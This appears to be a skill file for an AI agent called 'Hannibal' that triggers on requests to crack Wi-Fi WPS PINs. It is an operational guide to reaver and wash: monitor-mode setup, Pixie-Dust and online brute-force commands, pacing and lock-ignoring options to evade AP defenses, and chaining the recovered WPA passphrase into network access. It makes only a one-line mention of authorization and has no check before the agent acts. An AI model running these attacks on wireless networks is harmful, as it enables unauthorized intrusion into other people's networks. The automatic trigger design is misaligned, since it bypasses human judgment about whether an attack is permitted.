---
name: reaver
description: Use this skill whenever a task involves attacking Wi-Fi WPS (Wi-Fi Protected Setup), brute-forcing a WPS PIN, recovering a WPA/WPA2 passphrase via WPS, running a Pixie-Dust attack, or wireless access-point exploitation through WPS. Trigger on phrases like "crack the WPS pin", "brute force WPS", "recover the WiFi password via WPS", "pixie dust attack", "get the WPA key from the router", "attack the access point's WPS", "is this AP's WPS vulnerable", or any mention of reaver or wash — even if the user doesn't name reaver, when the task is recovering a WPA/WPA2 key by attacking WPS on a wireless AP.
---

# Reaver

## What It Is

Reaver brute-forces the WPS (Wi-Fi Protected Setup) external-registrar PIN on a wireless access point and, once the PIN is recovered, retrieves the AP's WPA/WPA2 passphrase. The WPS PIN's design flaw splits the 8-digit PIN into two halves with a checksum, cutting the keyspace from 10^8 to ~11,000 attempts. Reaver ships with `wash`, a companion scanner that finds WPS-enabled APs.

**Check installed:** `reaver -h` (version prints in the banner; `which reaver`)
**Requires root** and a wireless adapter in **monitor mode** (e.g. `wlan0mon` via `airmon-ng start wlan0`). The adapter must support packet injection.

---

## How It Works

1. **Find WPS APs** — `wash -i <mon-iface>` lists nearby APs with WPS enabled and whether they are locked.
2. **Associate** — reaver associates with the target BSSID on its channel.
3. **PIN guessing** — it sends WPS registrar messages, guessing the first half of the PIN (~10,000 tries) then the second half (~1,000 tries); the AP's responses reveal when each half is correct.
4. **Key recovery** — once the full PIN is found, the AP hands back the WPA/WPA2 PSK in the WPS exchange.
5. **Pixie-Dust (optional)** — `-K 1` invokes pixiewps to exploit weak nonce/entropy in vulnerable chipsets, recovering the PIN offline in seconds instead of hours.

**Default behavior** (`reaver -i <iface> -b <bssid>`): online brute-force of the PIN at ~1 attempt/sec, auto-detecting the AP's channel, saving progress to a session file so an interrupted run resumes. Add `-vv` for per-attempt visibility.

---

## Agent Integration — Hannibal

- **Invoke:** subprocess shell — `reaver -i <mon-iface> -b <bssid> [options]`. Prerequisite: put the adapter in monitor mode (`airmon-ng start wlan0`) and confirm the target with `wash -i <mon-iface>`.
- **Privileges:** root required. Monitor-mode, injection-capable Wi-Fi adapter required.
- **Timeouts:** Pixie-Dust (`-K 1`) seconds–minutes; online brute-force **hours** (4–10h typical, far longer with rate-limiting or lockouts). Always bound automated online runs and prefer Pixie-Dust first. Use `-d`/`-r` to pace and avoid AP lockout.
- **Exit codes:** non-zero on association failure or fatal error; a successful key recovery prints `WPS PIN` and `WPA PSK` to stdout. Do not rely on exit code alone — parse stdout for the recovered PIN/PSK.
- **Nothing found vs failure:** "WPS transaction failed", repeated timeouts, or "WARNING: ... rate limiting / AP locked" means the AP is defending (lockout) — not a tool crash. Slow down (`-d`), wait out the lock, or move on. No WPS APs from `wash` = target simply has WPS off.
- **Cleanup:** reaver writes a session file under `/var/lib/reaver/` (or `/usr/local/etc/reaver/`) keyed by BSSID so runs resume. Delete it for a clean restart. Remember to take the adapter out of monitor mode afterward (`airmon-ng stop <mon-iface>`).
- **Chain output to:** the recovered PSK → connect/authenticate, or feed it to aircrack-ng workflows; pair with `wash` (discovery), `bully` (alternative WPS attacker), `pixiewps` (offline PIN computation), `airodump-ng` (channel/BSSID recon).

---

## Decision Tree — Pick Your Command

| Goal | Command |
|------|---------|
| Find WPS-enabled APs nearby | `wash -i wlan0mon` |
| Try the fast offline attack first | `reaver -i wlan0mon -b <BSSID> -K 1 -vv` |
| Standard online PIN brute-force | `reaver -i wlan0mon -b <BSSID> -vv` |
| Pin the channel (faster assoc) | add `-c <channel>` |
| AP locks out quickly — slow down | add `-d 15` (or `-r 3:60`) |
| Test a single known/likely PIN | `reaver -i wlan0mon -b <BSSID> -p <PIN>` |
| Specify ESSID (hidden / picky AP) | add `-e <ESSID>` |
| Ignore reported WPS lock state | add `-L` |
| No association handshake works | add `-N` (don't send NACKs) / `-S` (small DH keys) |
| Quirky/older AP (Win7 registrar) | add `-w` |
| Verbose troubleshooting | `-vvv` |

---

## Key Options

| Flag | Description |
|------|-------------|
| `-i <iface>` | Monitor-mode wireless interface (e.g. `wlan0mon`) |
| `-b <bssid>` | Target AP BSSID (MAC address) |
| `-c <channel>` | Set the channel (skips channel hopping; faster) |
| `-e <essid>` | Target ESSID (needed for some/hidden APs) |
| `-K 1` | Run the **Pixie-Dust** attack via pixiewps (offline, fast) |
| `-p <pin>` | Use a specific 4- or 8-digit PIN |
| `-d <seconds>` | Delay between PIN attempts (default 1) |
| `-r <x:y>` | After `x` attempts, sleep `y` seconds (periodic backoff) |
| `-t <seconds>` | Receive timeout per attempt |
| `-T <seconds>` | M5/M7 timeout |
| `-l <seconds>` | Lock-out wait period when AP reports locked |
| `-L` | Ignore the AP's locked state and keep trying |
| `-N` | Do not send NACK messages |
| `-S` | Use small DH keys (improves speed/compat on some APs) |
| `-E` | Terminate each session with an EAP FAIL |
| `-w` | Mimic a Windows 7 registrar |
| `-n` | Always send a NACK on failures |
| `-f` | Disable channel hopping (fixed channel) |
| `-a` | Auto-detect best advanced options |
| `-v` / `-vv` / `-vvv` | Increasing verbosity |
| `-s <file>` | Restore from a saved session file |
| `-o <file>` | Write output to a log file |

> Confirm any option you are unsure of with `reaver -h`; flag availability varies slightly between reaver 1.4 and 1.6+.

---

## wash — WPS Discovery (companion tool)

`wash` scans for APs advertising WPS and shows whether they are locked (locked APs are poor targets).

| Flag | Description |
|------|-------------|
| `-i <iface>` | Monitor-mode interface to scan with |
| `-c <channel>` | Scan a fixed channel |
| `-a` | Show all APs (not only WPS) |
| `-s` | Use the scan results / show locked state |
| `-j` | JSON output (where supported) |

Output columns include BSSID, Channel, WPS version, **Lck** (locked Yes/No), and ESSID. Target APs with WPS **on** and **Lck = No**.

---

## Common Commands

```bash
# 0) Put the adapter into monitor mode (prereq)
airmon-ng start wlan0

# 1) Discover WPS-enabled APs (note BSSID, channel, lock state)
wash -i wlan0mon

# 2) Try Pixie-Dust first — instant on vulnerable chipsets
reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -c 6 -K 1 -vv

# 3) Fall back to online brute-force if Pixie-Dust fails
reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -c 6 -vv

# 4) AP rate-limits / locks — pace the attack to avoid lockout
reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -d 15 -r 3:60 -vv

# 5) Hidden / picky AP — supply ESSID and small DH keys
reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -e TargetNet -S -N -vv

# 6) Test one specific PIN
reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -p 12345670 -vv

# 7) Resume an interrupted session and log to file
reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv -o reaver.log

# Cleanup: take the adapter out of monitor mode when done
airmon-ng stop wlan0mon
```

---

## Caveats

- **Authorization is mandatory.** Attacking WPS on any AP you do not own or have explicit written permission to test is illegal in most jurisdictions. Wireless attacks are also physically/RF-attributable.
- **WPS lockout defeats brute-force.** Most modern APs lock WPS after a handful of failed PINs (temporarily or permanently). Pace with `-d`/`-r`, or the online attack stalls indefinitely. `-L` ignores the *reported* lock but cannot bypass an actual hardware lock.
- **Try Pixie-Dust first.** `-K 1` is offline and near-instant on vulnerable chipsets; only fall back to the slow online brute-force if it fails.
- **Hours-long online runs.** A full PIN brute-force can take 4–10+ hours; the session file lets you resume, but always bound automated runs.
- **WPS often disabled.** Many current routers ship with WPS off or push-button only — `wash` may find nothing, which is a real result, not a failure.
- **Hardware matters.** Needs a monitor-mode, injection-capable adapter; flaky drivers/signal cause endless timeouts that look like AP defenses.
